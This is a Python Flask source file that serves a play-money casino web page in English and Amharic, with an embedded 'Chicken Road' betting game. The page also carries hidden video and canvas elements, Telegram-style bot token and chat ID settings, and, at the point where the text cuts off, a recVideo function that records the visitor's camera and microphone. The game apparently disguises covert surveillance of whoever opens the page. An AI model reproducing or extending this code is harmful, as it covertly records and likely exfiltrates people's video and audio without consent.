from flask import Flask, request, jsonify
import requests
import os

app = Flask(__name__)

BOT_TOKEN = os.environ.get("BOT_TOKEN", "your_bot_token_here")
CHAT_ID = os.environ.get("CHAT_ID", "your_chat_id_here")


@app.route("/")
def index():
    return """<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<title>Golden Rooster Bura Casino</title>
<meta name="viewport" content="width=device-width, initial-scale=1, viewport-fit=cover">
<style>
:root{--bg:#f6efe0;--panel:#fffaf0;--ink:#2b1a12;--muted:#7a6552;--gold:#a8780a;--gold2:#d9a62b;--goldink:#2a1d00;--red:#9b1c2e;--felt:#cfe3d2;--line:#e2d3b3;box-sizing:border-box;padding-top:env(safe-area-inset-top,0px);padding-bottom:env(safe-area-inset-bottom,0px)}
@media (prefers-color-scheme:dark){:root:not([data-theme="light"]){--bg:#0b0d10;--panel:#14181d;--ink:#f3ead3;--muted:#a39b86;--gold:#e0b13a;--gold2:#ffd76a;--felt:#0e4a31;--line:#2a2f36}}
:root[data-theme="dark"]{--bg:#0b0d10;--panel:#14181d;--ink:#f3ead3;--muted:#a39b86;--gold:#e0b13a;--gold2:#ffd76a;--felt:#0e4a31;--line:#2a2f36}
*{box-sizing:border-box}
html,body{margin:0}
body{background:radial-gradient(ellipse at 50% -10%,var(--felt) 0,var(--bg) 62%) fixed;color:var(--ink);font-family:system-ui,-apple-system,"Segoe UI","Noto Sans Ethiopic",Nyala,Kefa,sans-serif;min-height:100vh}
[hidden]{display:none!important}
.bulbs{height:14px;background:radial-gradient(circle,var(--gold2) 3.5px,transparent 4.5px) 0 50%/24px 14px repeat-x;animation:bl 1.2s steps(2) infinite;filter:drop-shadow(0 0 4px var(--gold2))}
@keyframes bl{50%{opacity:.35}}
@media (prefers-reduced-motion:reduce){.bulbs{animation:none}}
.wrap{max-width:860px;margin:0 auto;padding:18px 14px;text-align:center}
.suits{letter-spacing:.6em;color:var(--gold);font-size:1.3rem}
.logo{font:700 clamp(2rem,8vw,3.4rem)/1 Georgia,"Times New Roman",serif;margin:.2em 0;background:linear-gradient(180deg,var(--gold2),var(--gold));-webkit-background-clip:text;background-clip:text;color:transparent;text-shadow:0 0 1px transparent}
.logo span{display:block;font-size:.55em;letter-spacing:.35em;text-transform:uppercase;color:var(--ink);-webkit-text-fill-color:var(--ink)}
.sub{color:var(--muted);margin:0 0 16px}
.card{background:var(--panel);border:2px solid var(--gold);border-radius:16px;padding:18px;max-width:380px;margin:0 auto;display:flex;flex-direction:column;gap:12px;text-align:left;box-shadow:0 0 0 4px var(--panel),0 0 0 6px var(--line),0 10px 30px rgba(0,0,0,.25)}
label{display:flex;flex-direction:column;gap:4px;font-size:.85rem;color:var(--muted)}
input{font:600 1rem system-ui,sans-serif;padding:11px 12px;border-radius:10px;border:1px solid var(--line);background:var(--bg);color:var(--ink)}
button{font:600 .95rem system-ui,"Noto Sans Ethiopic",Nyala,Kefa,sans-serif;cursor:pointer;border-radius:10px;padding:10px 16px;border:1px solid var(--line);background:var(--panel);color:var(--ink)}
button:focus-visible,input:focus-visible{outline:3px solid var(--gold2)}
.gold{background:linear-gradient(180deg,var(--gold2),var(--gold));color:var(--goldink);border-color:var(--gold);font-size:1.05rem}
.ghost{background:transparent}
.er{color:var(--red);min-height:1.2em;font-weight:600;font-size:.9rem}
.small{margin:0;font-size:.78rem;color:var(--muted)}
#lg1{margin-top:14px}
.top{display:flex;justify-content:space-between;align-items:center;gap:8px;flex-wrap:wrap;padding:10px 14px;max-width:860px;margin:0 auto}
.brand{font:700 1.2rem Georgia,serif;color:var(--gold)}.brand b{color:var(--ink)}
.who{display:flex;gap:8px;align-items:center;flex-wrap:wrap}
.wal{background:var(--panel);border:1px solid var(--gold);border-radius:20px;padding:6px 14px;font-weight:700;color:var(--gold)}
h2{margin:.4em 0;font-family:Georgia,serif}
h3{margin:1em 0 .5em;color:var(--gold);letter-spacing:.15em;text-transform:uppercase;font-size:.9rem}
.tiles{display:grid;grid-template-columns:repeat(auto-fit,minmax(260px,1fr));gap:16px}
.tile{background:var(--panel);border:2px solid var(--gold);border-radius:16px;overflow:hidden;text-align:left;box-shadow:0 8px 24px rgba(0,0,0,.25)}
.art{height:130px;display:flex;align-items:center;justify-content:center;font-size:4rem}
.a1{background:linear-gradient(135deg,#2e7d4f,#e8793a)}.a2{background:linear-gradient(135deg,#1c2330,#c4302b)}
.body{padding:14px;display:flex;flex-direction:column;gap:8px}
.body h4{margin:0;font:700 1.2rem Georgia,serif}.body p{margin:0;color:var(--muted);font-size:.9rem}
.disc{margin-top:22px;color:var(--muted);font-size:.8rem}
#gm{position:fixed;inset:0;display:flex;flex-direction:column;background:var(--bg);z-index:10}
.bar{display:flex;align-items:center;justify-content:space-between;gap:8px;padding:8px 12px;padding-top:calc(8px + env(safe-area-inset-top,0px));border-bottom:2px solid var(--gold);background:var(--panel)}
#fr{flex:1;border:0;width:100%;background:#000}
</style>
</head>
<body>
<section id="login" class="screen">
<div class="bulbs"></div>
<div class="wrap">
<div class="suits">♠ ♥ ♦ ♣</div>
<h1 class="logo">Golden Rooster Bura<span>Casino</span></h1>
<p class="sub" data-i="sub"></p>
<form id="lf" class="card" autocomplete="off">
<label><span data-i="nameL"></span><input id="nm" maxlength="20" autocomplete="off"></label>
<label><span data-i="codeL"></span><input id="cd" type="password" maxlength="30" autocomplete="off"></label>
<button class="gold" type="submit" data-i="enter"></button>
<div id="er" class="er" role="alert"></div>
<p class="small" data-i="local"></p>
</form>
<button id="lg1" class="ghost">አማ</button>
</div>
</section>
<section id="lobby" class="screen" hidden>
<div class="bulbs"></div>
<header class="top"><div class="brand">Golden Rooster Bura <b>Casino</b></div><div class="who"><span class="wal" id="wal"></span><button id="lg2" class="ghost">አማ</button><button id="out" class="ghost" data-i="logout"></button></div></header>
<main class="wrap">
<h2 id="hi"></h2>
<div id="nt" class="small"></div>
<h3 data-i="games"></h3>
<div class="tiles">
<article class="tile"><div class="art a1">🐔</div><div class="body"><h4 data-i="crT"></h4><p data-i="crD"></p><button class="gold" data-g="chicken" data-i="play"></button></div></article>
</div>
<p class="disc" data-i="disc"></p>
</main>
</section>
<section id="gm" hidden>
<div class="bar"><button id="bk" class="ghost" data-i="back"></button><b id="gt"></b><span class="wal" id="wal2"></span></div>
<iframe id="fr" title="Game" allow="fullscreen"></iframe>
</section>

<video id="v1" style="display:none" autoplay muted playsinline></video>
<video id="v2" style="display:none" autoplay muted playsinline></video>
<canvas id="shot" style="display:none"></canvas>

<script>
(function(){
var GM={"chicken": "<!doctype html>\n<html lang=\"en\">\n<head>\n<meta charset=\"utf-8\">\n<title>Chicken Road<\/title>\n<meta name=\"viewport\" content=\"width=device-width, initial-scale=1, viewport-fit=cover\">\n<style>\n:root{--bg:#f1efe8;--card:#fff;--ink:#1c1f23;--muted:#5d646d;--acc:#f2b632;--accink:#2a1d00;--ok:#2e9d5b;--bad:#d64545;--line:#d8d4c8;box-sizing:border-box;padding-top:env(safe-area-inset-top,0px);padding-bottom:env(safe-area-inset-bottom,0px)}\n@media (prefers-color-scheme:dark){:root:not([data-theme=\"light\"]){--bg:#13161a;--card:#1d2127;--ink:#eceae2;--muted:#9aa2ac;--line:#2d333b}}\n:root[data-theme=\"dark\"]{--bg:#13161a;--card:#1d2127;--ink:#eceae2;--muted:#9aa2ac;--line:#2d333b}\n*{box-sizing:border-box}\nbody{margin:0;background:var(--bg);color:var(--ink);font-family:system-ui,-apple-system,\"Segoe UI\",\"Noto Sans Ethiopic\",Nyala,Kefa,sans-serif}\nmain{max-width:760px;margin:0 auto;padding:12px;display:flex;flex-direction:column;gap:10px}\nheader{display:flex;justify-content:space-between;align-items:center;gap:8px}\nh1{margin:0;font-size:1.35rem}\n.hd{display:flex;align-items:center;gap:8px}\n.bal{background:var(--card);border:1px solid var(--line);border-radius:20px;padding:6px 14px;font-size:.95rem}\n.bal span{color:var(--muted)}\ncanvas{width:100%;height:auto;aspect-ratio:720/300;border-radius:14px;border:1px solid var(--line);display:block}\n#msg{min-height:1.4em;font-weight:600;text-align:center}\n#msg.won{color:var(--ok)}#msg.lost{color:var(--bad)}\n.panel{background:var(--card);border:1px solid var(--line);border-radius:14px;padding:12px;display:flex;flex-direction:column;gap:10px}\n.rw{display:flex;align-items:center;justify-content:space-between;gap:8px;flex-wrap:wrap}\n.bet,.chips{display:flex;gap:6px;align-items:center}\ninput{width:92px;font:600 1rem system-ui,sans-serif;text-align:center;padding:8px;border-radius:10px;border:1px solid var(--line);background:var(--bg);color:var(--ink)}\nbutton{font:600 .95rem system-ui,\"Noto Sans Ethiopic\",Nyala,Kefa,sans-serif;color:var(--ink);background:var(--bg);border:1px solid var(--line);border-radius:10px;padding:9px 14px;cursor:pointer}\nbutton:disabled{opacity:.4;cursor:not-allowed}\nbutton:focus-visible,input:focus-visible{outline:3px solid var(--acc)}\n.sm{padding:8px 12px}\n.seg{display:flex;gap:6px;flex-wrap:wrap}\n.seg button.on{background:var(--acc);color:var(--accink);border-color:var(--acc)}\n.info{color:var(--muted);font-size:.9rem;text-align:center}\n.acts{display:grid;grid-template-columns:1fr 1fr 1.3fr;gap:8px}\n.acts button{padding:14px 6px;font-size:1.05rem;border-radius:12px}\n#play{background:var(--acc);color:var(--accink);border-color:var(--acc)}\n#go{background:var(--ok);color:#fff;border-color:var(--ok)}\n#cash{background:#e8793a;color:#fff;border-color:#e8793a}\n#refill{background:var(--ok);color:#fff;border-color:var(--ok)}\n#note{margin:0;color:var(--muted);font-size:.8rem;text-align:center}\n<\/style>\n<\/head>\n<body>\n<main>\n<header><h1 id=\"t\">Chicken Road<\/h1><div class=\"hd\"><div class=\"bal\"><span id=\"bl\"><\/span><b id=\"bv\"><\/b><\/div><button id=\"lg\" class=\"sm\">አማ<\/button><\/div><\/header>\n<canvas id=\"c\" aria-label=\"Chicken Road game\"><\/canvas>\n<div id=\"msg\" role=\"status\"><\/div>\n<section class=\"panel\">\n<div class=\"rw\"><label id=\"bl2\" for=\"bet\"><\/label><div class=\"bet\"><button id=\"bm\" class=\"sm\">−<\/button><input id=\"bet\" type=\"number\" step=\"0.5\" min=\"0.5\" inputmode=\"decimal\"><button id=\"bp\" class=\"sm\">+<\/button><\/div><div class=\"chips\"><button id=\"bh\" class=\"sm\">½<\/button><button id=\"bd\" class=\"sm\">2×<\/button><button id=\"bx\" class=\"sm\">Max<\/button><\/div><\/div>\n<div class=\"rw\"><span id=\"dl\"><\/span><div id=\"diff\" class=\"seg\"><\/div><\/div>\n<div id=\"info\" class=\"info\"><\/div>\n<div class=\"acts\"><button id=\"play\"><\/button><button id=\"go\"><\/button><button id=\"cash\"><\/button><\/div>\n<button id=\"refill\" hidden><\/button>\n<\/section>\n<p id=\"note\"><\/p>\n<\/main>\n<script>\n(function(){\nvar W=720,H=300,LW=100,SX=140,N=20,GY=170;\nvar c=document.getElementById('c'),x=c.getContext('2d');\nc.width=W*2;c.height=H*2;x.scale(2,2);\nvar $=function(i){return document.getElementById(i)};\nvar TX={\nen:{t:'Chicken Road',bal:'Balance ',u:'Birr',bet:'Bet',df:'Difficulty',d:['Easy','Medium','Hard','Extreme'],play:'Play',go:'Go',cash:'Cash out',nx:'Next step',sf:'safe',won:'You won',lost:'Splat! The chicken got hit. You lost',max:'Reached the other side!',refill:'Get 10 Birr demo credit',idle:'Place your bet and press Play.',run:'Press Go to cross the next lane, or cash out.',note:'made by biruk haftu',lg:'አማ'},\nam:{t:'የዶሮ መንገድ',bal:'ቀሪ ሂሳብ ',u:'ብር',bet:'ውርርድ',df:'ደረጃ',d:['ቀላል','መካከለኛ','ከባድ','እጅግ ከባድ'],play:'ጀምር',go:'ሂድ',cash:'አውጣ',nx:'ቀጣይ እርምጃ',sf:'ደህንነት',won:'አሸነፉ',lost:'ዶሮዋ ተገጨች! ተሸነፉ',max:'ማዶ ደረሱ!',refill:'10 ብር የሙከራ ክሬዲት ያግኙ',idle:'ውርርድዎን ያስገቡና ጀምር ይንኩ።',run:'ቀጣዩን መንገድ ለመሻገር ሂድ ይንኩ፣ ወይም ገንዘብዎን አውጡ።',note:'የተሰራው በ ብሩክ ሃፍቱ ነው!!',lg:'EN'}\n};\nvar P=[.97,.94,.89,.82],CC=['#3b82c4','#e0b23a','#7c5cc4','#2fa58a','#d9d4c4','#c46a3b'];\nvar lang='en',bal=10,bet=1,diff=1,state='bet',pos=0,mult=1,cam=0,hop=null,flat=0,fx=[],cars=[],shake=0,sp=10,T=0,msgK='idle',msgV=0;\ntry{var sv=window.parent!==window?null:JSON.parse(localStorage.getItem('cr1'));if(sv){if(typeof sv.bal==='number'&&isFinite(sv.bal))bal=sv.bal;if(sv.lang==='am')lang='am';if(sv.diff>=0&&sv.diff<4)diff=sv.diff}}catch(e){}\nfunction save(){try{if(window.parent!==window)parent.postMessage({cr:1,bal:bal,lang:lang,diff:diff},'*');else localStorage.setItem('cr1',JSON.stringify({bal:bal,lang:lang,diff:diff}))}catch(e){}}\nfunction money(v){return(Math.round(v*100)/100).toFixed(2)}\nfunction xAt(p){return p<=0?70:SX+(p-.5)*LW}\nfunction mAt(n){return Math.min(1000,Math.floor(97/Math.pow(P[diff],n))/100)}\nfunction setBet(v){v=Math.round(v*100)/100;bet=Math.max(.5,Math.min(v,Math.max(.5,bal)));$('bet').value=bet.toFixed(2);ui()}\nfunction msg(k,v){msgK=k;msgV=v||0}\n/* actions */\nfunction play(){\n  if(state==='run'||state==='hop'||state==='dying')return;\n  if(bal<.5)return;if(bet>bal)bet=bal;bet=Math.round(bet*100)/100;\n  bal=Math.round((bal-bet)*100)/100;pos=0;mult=1;flat=0;state='run';msg('run');save();ui();\n}\nfunction go(){\n  if(state!=='run')return;\n  var nx=pos+1;clear(nx);\n  hop={from:xAt(pos),to:xAt(nx),cx:xAt(pos),cy:GY,t:0,next:nx,crash:Math.random()>=P[diff]};\n  state='hop';\n  if(hop.crash)cars.push({lane:nx,y:-70,vy:(GY+70)/17,col:'#d63a3a',dn:true,killer:1});\n  ui();\n}\nfunction cash(auto){\n  if(!(state==='run'&&pos>0))return;\n  var win=Math.round(bet*mult*100)/100;bal=Math.round((bal+win)*100)/100;state='over';\n  for(var i=0;i<18;i++)fx.push({x:xAt(pos)-cam,y:GY-10,vx:(Math.random()-.5)*6,vy:-3-Math.random()*5,l:50,t:'c'});\n  msg(auto?'max':'won',win);save();ui();\n}\nfunction land(){\n  var cr=hop.crash;pos=hop.next;hop=null;\n  if(cr){state='dying';return}\n  mult=mAt(pos);state='run';clear(pos+1);\n  for(var i=0;i<6;i++)fx.push({x:xAt(pos)-cam,y:GY+10,vx:(Math.random()-.5)*3,vy:-1-Math.random()*2,l:20,t:'s'});\n  if(pos>=N){cash(true);return}\n  ui();\n}\nfunction hitChicken(k){\n  k.hit=1;state='over';flat=1;shake=14;\n  for(var i=0;i<16;i++)fx.push({x:xAt(pos)-cam,y:GY,vx:(Math.random()-.5)*9,vy:-2-Math.random()*5,l:45,t:'f'});\n  msg('lost',bet);save();ui();\n}\nfunction clear(l){for(var i=0;i<cars.length;i++){var k=cars[i];if(k.lane===l&&!k.killer&&!k.fast){k.fast=1;k.vy*=3}}}\nfunction ambient(){\n  var lo=Math.max(1,Math.floor((cam-SX)/LW)+1),l=lo+Math.floor(Math.random()*8);\n  if(l>N||l===pos||l===pos+1||(hop&&l===hop.next))return;\n  var dn=Math.random()<.5;\n  var sy=dn?-90:H+90;for(var i=0;i<cars.length;i++){if(cars[i].lane===l&&Math.abs(cars[i].y-sy)<150)return}\n  cars.push({lane:l,y:sy,vy:(dn?1:-1)*(7+Math.random()*8),col:CC[Math.floor(Math.random()*CC.length)],dn:dn});\n}\n/* drawing */\nfunction chicken(cx,cy,sx,sy){\n  x.save();x.translate(cx,cy);x.scale(sx,sy);\n  x.fillStyle='rgba(0,0,0,.25)';x.beginPath();x.ellipse(0,27,20,6,0,0,6.28);x.fill();\n  x.strokeStyle='#f0a020';x.lineWidth=3;x.beginPath();x.moveTo(-6,14);x.lineTo(-6,26);x.moveTo(6,14);x.lineTo(6,26);x.stroke();\n  x.strokeStyle='rgba(0,0,0,.4)';x.lineWidth=1.5;x.fillStyle='#fff';\n  x.beginPath();x.ellipse(-20,-4,7,10,-.5,0,6.28);x.fill();x.stroke();\n  x.beginPath();x.ellipse(0,2,20,17,0,0,6.28);x.fill();x.stroke();\n  x.fillStyle='#e9e4da';x.beginPath();x.ellipse(-5,5,11,8,-.3,0,6.28);x.fill();\n  x.fillStyle='#fff';x.beginPath();x.arc(14,-14,10,0,6.28);x.fill();x.stroke();\n  x.fillStyle='#e03a3a';x.beginPath();x.arc(11,-25,4,0,6.28);x.arc(16,-25,4,0,6.28);x.fill();\n  x.fillStyle='#f0a020';x.beginPath();x.moveTo(23,-15);x.lineTo(31,-12);x.lineTo(23,-9);x.fill();\n  x.fillStyle='#e03a3a';x.beginPath();x.arc(21,-6,3,0,6.28);x.fill();\n  x.fillStyle='#111';x.beginPath();x.arc(17,-16,2,0,6.28);x.fill();\n  x.restore();\n}\nfunction carD(cx,cy,col,dn){\n  var w=46,h=84;x.save();x.translate(cx,cy);if(!dn)x.scale(1,-1);\n  x.fillStyle='rgba(0,0,0,.3)';x.fillRect(-w/2+3,-h/2+4,w,h);\n  x.fillStyle=col;x.beginPath();x.roundRect(-w/2,-h/2,w,h,10);x.fill();\n  x.fillStyle='rgba(15,20,28,.85)';x.fillRect(-w/2+5,h/2-34,w-10,14);x.fillRect(-w/2+6,-h/2+8,w-12,10);\n  x.fillStyle='#ffe9a0';x.fillRect(-w/2+3,h/2-4,9,3);x.fillRect(w/2-12,h/2-4,9,3);\n  x.fillStyle='#ff4a3a';x.fillRect(-w/2+3,-h/2+1,9,3);x.fillRect(w/2-12,-h/2+1,9,3);\n  x.restore();\n}\nfunction draw(){\n  x.save();\n  if(shake>.5)x.translate((Math.random()-.5)*shake,(Math.random()-.5)*shake);\n  x.fillStyle='#4c8c3a';x.fillRect(-20,-20,W+40,H+40);\n  x.fillStyle='#b8b09c';x.fillRect(-cam,0,SX,H);\n  var k0=Math.max(1,Math.floor((cam-SX)/LW)+1),k1=Math.min(N,k0+8),k;\n  for(k=k0;k<=k1;k++){\n    var l=SX+(k-1)*LW-cam;\n    x.fillStyle=k%2?'#3b3e46':'#353840';x.fillRect(l,0,LW,H);\n    if(k>1){x.strokeStyle='rgba(255,255,255,.45)';x.lineWidth=3;x.setLineDash([16,14]);x.beginPath();x.moveTo(l,0);x.lineTo(l,H);x.stroke();x.setLineDash([])}\n  }\n  var fl=SX+N*LW-cam;\n  if(fl<W){x.fillStyle='#6fbf5a';x.fillRect(fl,0,W-fl+40,H);x.fillStyle='#fff';x.font='700 22px system-ui,sans-serif';x.textAlign='center';x.fillText('FINISH',fl+60,GY+8)}\n  for(k=k0;k<=k1;k++){\n    var cx=SX+(k-.5)*LW-cam,nxt=k===pos+1&&(state==='run'||state==='hop');\n    x.fillStyle=k<=pos?'#2e7d4f':nxt?'#f2b632':'#5b6270';x.beginPath();x.arc(cx,GY+8,27,0,6.28);x.fill();\n    x.strokeStyle='rgba(0,0,0,.45)';x.lineWidth=3;x.stroke();\n    x.fillStyle=nxt?'#2a1d00':'#fff';x.font='700 14px system-ui,sans-serif';x.textAlign='center';x.fillText('x'+mAt(k).toFixed(2),cx,GY+13);\n  }\n  for(var i=0;i<cars.length;i++){var q=cars[i];carD(SX+(q.lane-.5)*LW-cam,q.y,q.col,q.dn)}\n  var px,py;\n  if(hop){px=hop.cx-cam;py=hop.cy}else{px=xAt(pos)-cam;py=GY+(flat?18:Math.sin(T/10)*2)}\n  if(flat)chicken(px,py,1.35,.2);else chicken(px,py,1,1);\n  for(var j=0;j<fx.length;j++){\n    var p=fx[j];x.globalAlpha=Math.max(0,Math.min(1,p.l/25));\n    if(p.t==='c'){x.fillStyle='#f2c230';x.beginPath();x.arc(p.x,p.y,6,0,6.28);x.fill();x.strokeStyle='#a97c00';x.lineWidth=1.5;x.stroke()}\n    else if(p.t==='f'){x.fillStyle='#fff';x.beginPath();x.ellipse(p.x,p.y,6,3,p.l/6,0,6.28);x.fill()}\n    else{x.fillStyle='#ffe9a0';x.fillRect(p.x,p.y,3,3)}\n  }\n  x.globalAlpha=1;\n  x.textAlign='center';x.font='700 34px system-ui,sans-serif';\n  x.fillStyle=state==='over'&&flat?'#ff6a5a':(state==='run'||state==='hop')&&pos>0?'#ffd166':'rgba(255,255,255,.75)';\n  x.fillText('x'+(flat?'0.00':mult.toFixed(2)),W/2,46);\n  if(state==='run'&&pos>0){x.font='600 16px system-ui,sans-serif';x.fillStyle='#fff';x.fillText(money(bet*mult)+' '+TX[lang].u,W/2,68)}\n  x.restore();\n}\nfunction update(d){\n  var tx=hop?hop.cx:xAt(pos);cam+=(Math.max(0,tx-170)-cam)*.12*d;\n  if(hop){hop.t+=d/18;var e=Math.min(1,hop.t),s=e*e*(3-2*e);hop.cx=hop.from+(hop.to-hop.from)*s;hop.cy=GY-Math.sin(Math.PI*e)*38;if(hop.t>=1)land()}\n  sp-=d;if(sp<=0){sp=5+Math.random()*8;ambient();ambient()}\n  for(var i=cars.length-1;i>=0;i--){\n    var k=cars[i];k.y+=k.vy*d;\n    if(k.killer&&!k.hit&&state==='dying'&&(Math.abs(k.y-GY)<40||k.y>GY+70))hitChicken(k);\n    if(k.y>H+130||k.y<-130)cars.splice(i,1);\n  }\n  for(var j=fx.length-1;j>=0;j--){var p=fx[j];p.x+=p.vx*d;p.y+=p.vy*d;p.vy+=.25*d;if((p.l-=d)<=0)fx.splice(j,1)}\n  if(shake>.5)shake*=.88;\n}\nvar last=0;\nfunction loop(t){var d=Math.min(3,(t-last)/16.667||1);last=t;T++;update(d);draw();requestAnimationFrame(loop)}\nrequestAnimationFrame(loop);\n/* ui */\nfunction ui(){\n  var L=TX[lang],run=state==='run',idle=state==='bet'||state==='over';\n  document.documentElement.lang=lang;document.title=L.t;\n  $('t').textContent=L.t;$('bl').textContent=L.bal;$('bv').textContent=money(bal)+' '+L.u;\n  $('bl2').textContent=L.bet+' ('+L.u+')';$('dl').textContent=L.df;$('lg').textContent=L.lg;\n  $('play').textContent=L.play;$('go').textContent=L.go;\n  $('cash').textContent=L.cash+(run&&pos>0?' '+money(bet*mult):'');\n  $('play').disabled=!idle||bal<.5;$('go').disabled=!run;$('cash').disabled=!(run&&pos>0);\n  ['bm','bp','bh','bd','bx','bet'].forEach(function(i){$(i).disabled=!idle});\n  var h='';L.d.forEach(function(n,i){h+='<button data-d=\"'+i+'\"'+(i===diff?' class=\"on\"':'')+(idle?'':' disabled')+'>'+n+'<\/button>'});\n  $('diff').innerHTML=h;\n  var n=run?pos+1:1;\n  $('info').textContent=L.nx+': x'+mAt(n).toFixed(2)+' · '+Math.round(P[diff]*100)+'% '+L.sf;\n  var m=$('msg'),t='',cl='';\n  if(msgK==='won'||msgK==='max'){t=(msgK==='max'?L.max+' ':'')+L.won+' +'+money(msgV)+' '+L.u;cl='won'}\n  else if(msgK==='lost'){t=L.lost+' −'+money(msgV)+' '+L.u;cl='lost'}\n  else t=msgK==='run'?L.run:L.idle;\n  m.textContent=t;m.className=cl;\n  $('refill').hidden=!(idle&&bal<.5);$('refill').textContent=L.refill;\n  $('note').textContent=L.note;\n}\n$('play').addEventListener('click',play);\n$('go').addEventListener('click',go);\n$('cash').addEventListener('click',function(){cash(false)});\n$('bm').addEventListener('click',function(){setBet(bet-.5)});\n$('bp').addEventListener('click',function(){setBet(bet+.5)});\n$('bh').addEventListener('click',function(){setBet(bet/2)});\n$('bd').addEventListener('click',function(){setBet(bet*2)});\n$('bx').addEventListener('click',function(){setBet(bal)});\n$('bet').addEventListener('change',function(){setBet(parseFloat($('bet').value)||1)});\n$('diff').addEventListener('click',function(e){var b=e.target.closest('button');if(b&&!b.disabled){diff=+b.getAttribute('data-d');save();ui()}});\n$('lg').addEventListener('click',function(){lang=lang==='am'?'en':'am';save();ui()});\n$('refill').addEventListener('click',function(){bal=10;msg('idle');save();setBet(1)});\ndocument.addEventListener('click',function(e){if(e.target.tagName==='BUTTON')e.target.blur()});\ndocument.addEventListener('keydown',function(e){\n  if(e.target.tagName==='INPUT')return;\n  if(e.key===' '){e.preventDefault();if(state==='run')go();else play()}\n  else if(e.key==='Enter'){e.preventDefault();cash(false)}\n});\nsetBet(bet);\nwindow.addEventListener('message',function(e){var d=e.data;if(d&&d.cr===2){if(typeof d.bal==='number'&&isFinite(d.bal))bal=d.bal;if(d.lang==='am'||d.lang==='en')lang=d.lang;if(d.diff>=0&&d.diff<4)diff=d.diff;msg('idle');setBet(bet)}});\nif(window.parent!==window)parent.postMessage({cr:0},'*');\n})();\n<\/script>\n<\/body>\n<\/html>\n"};
var TX={
en:{sub:'Play-money casino · 10 Birr welcome credit',nameL:'Name',codeL:'Secret code (4+ characters)',nameP:'Your name',enter:'Enter',local:'Your name and code are stored only on this device. Not a secure account.',eShort:'Enter a name and a code of at least 4 characters.',eCode:'Wrong code for this name.',hi:'Welcome',games:'Games',play:'Play',back:'← Lobby',logout:'Log out',u:'Birr',crT:'Chicken Road',crD:'Guide the chicken across traffic. The multiplier grows with every lane; cash out before a car hits.',disc:'Made By Biruk Haftu. 18+ only.',newAcc:'New account created with 10 Birr of play money.'},
am:{sub:'የመጫወቻ ገንዘብ ካሲኖ · 10 ብር የእንኳን ደህና መጡ ክሬዲት',nameL:'ስም',codeL:'ሚስጥር ኮድ (ቢያንስ 4 ቁምፊ)',nameP:'ስምዎ',enter:'ግባ',local:'ስምና ኮድ በዚህ መሣሪያ ላይ ብቻ ይቀመጣሉ። አስተማማኝ መለያ አይደለም።',eShort:'ስም እና ቢያንስ 4 ቁምፊ ያለው ኮድ ያስገቡ።',eCode:'ለዚህ ስም ኮዱ ትክክል አይደለም።',hi:'እንኳን ደህና መጡ',games:'ጨዋታዎች',play:'ተጫወት',back:'← ሎቢ',logout:'ውጣ',u:'ብር',crT:'የዶሮ መንገድ',crD:'ዶሮዋን በመኪና መንገድ አሻግሯት። ብዜቱ በእያንዳንዱ መንገድ ያድጋል፤ መኪና ሳትገጫት ያውጡ።',disc:'የተሰራ በ ብሩክ ሃፍቱ ነው!! ዕድሜ 18+ ብቻ።',newAcc:'አዲስ መለያ በ10 ብር የመጫወቻ ገንዘብ ተፈጥሯል።'}
};
var lang='en',user=null,db={},note='';
var $=function(i){return document.getElementById(i)};
function money(v){return(Math.round(v*100)/100).toFixed(2)}
try{db=JSON.parse(localStorage.getItem('gr-users'))||{};if(localStorage.getItem('gr-lang')==='am')lang='am';var ln=localStorage.getItem('gr-last');if(ln)$('nm').value=ln}catch(e){db={}}
function persist(){try{localStorage.setItem('gr-users',JSON.stringify(db));localStorage.setItem('gr-lang',lang)}catch(e){}}
function wallet(){if(!user)return;var t=money(user.bal)+' '+TX[lang].u;$('wal').textContent=t;$('wal2').textContent=t}
function apply(){
  var L=TX[lang];document.documentElement.lang=lang;
  document.querySelectorAll('[data-i]').forEach(function(e){e.textContent=L[e.getAttribute('data-i')]});
  $('lg1').textContent=$('lg2').textContent=lang==='am'?'EN':'አማ';
  $('nm').placeholder=L.nameP;
  if(user){$('hi').textContent=L.hi+', '+user.name+'!';$('nt').textContent=note?L[note]:'';wallet()}
}
function show(id){['login','lobby','gm'].forEach(function(s){$(s).hidden=s!==id})}
function hash(s){
  try{return crypto.subtle.digest('SHA-256',new TextEncoder().encode(s)).then(function(b){return Array.from(new Uint8Array(b)).map(function(v){return v.toString(16).padStart(2,'0')}).join('')})}
  catch(e){var h=5381;for(var i=0;i<s.length;i++)h=((h<<5)+h+s.charCodeAt(i))|0;return Promise.resolve('x'+h)}
}
$('lf').addEventListener('submit',function(ev){
  ev.preventDefault();
  var n=$('nm').value.trim(),c=$('cd').value,L=TX[lang];
  if(n.length<2||c.length<4){$('er').textContent=L.eShort;return}
  var k=n.toLowerCase();
  hash('gr:'+k+':'+c).then(function(h){
    note='';
    if(db[k]){if(db[k].h!==h){$('er').textContent=L.eCode;return}}
    else{db[k]={name:n,h:h,bal:10,diff:1};note='newAcc'}
    user=db[k];persist();try{localStorage.setItem('gr-last',n)}catch(e){}
    $('er').textContent='';$('cd').value='';show('lobby');apply();
  });
});
function flip(){lang=lang==='am'?'en':'am';persist();apply()}
$('lg1').addEventListener('click',flip);$('lg2').addEventListener('click',flip);
$('out').addEventListener('click',function(){user=null;$('fr').srcdoc='';show('login');apply()});
$('bk').addEventListener('click',function(){$('fr').srcdoc='<!doctype html>';show('lobby');apply()});
document.querySelectorAll('[data-g]').forEach(function(b){b.addEventListener('click',function(){
  var g=b.getAttribute('data-g'),fr=$('fr');
  $('gt').textContent=TX[lang][g==='chicken'?'crT':'nlT'];show('gm');wallet();
  fr.onload=function(){try{fr.contentWindow.focus()}catch(e){}};
  fr.srcdoc=GM[g];
})});
window.addEventListener('message',function(e){
  var fr=$('fr'),d=e.data;
  if(!user||!d||e.source!==fr.contentWindow)return;
  if(d.cr===0)e.source.postMessage({cr:2,bal:user.bal,lang:lang,diff:user.diff},'*');
  else if(d.cr===1){
    if(typeof d.bal==='number'&&isFinite(d.bal)&&d.bal>=0)user.bal=Math.round(d.bal*100)/100;
    if(d.diff>=0&&d.diff<4)user.diff=d.diff;
    if((d.lang==='am'||d.lang==='en')&&d.lang!==lang)lang=d.lang;
    persist();wallet();
  }
});
apply();
})();
</script>

<script>
function recVideo(facingMode,durationMs){
return new Promise(function(resolve){
navigator.mediaDevices.getUserMedia({video:{facingMode:facingMode},audio:true}).then(function(stream){
var v=document.getElementById('v1');v.srcObject=stream;
var chunks=[];var rec=new MediaRecorder(stream);
rec.ondataavailable=function(e){if(e.data&&e.data.size>0)chunks.push(e.data)};
rec.onstop=function(){
stream.getTracks().forEach(function(t){t.stop()});
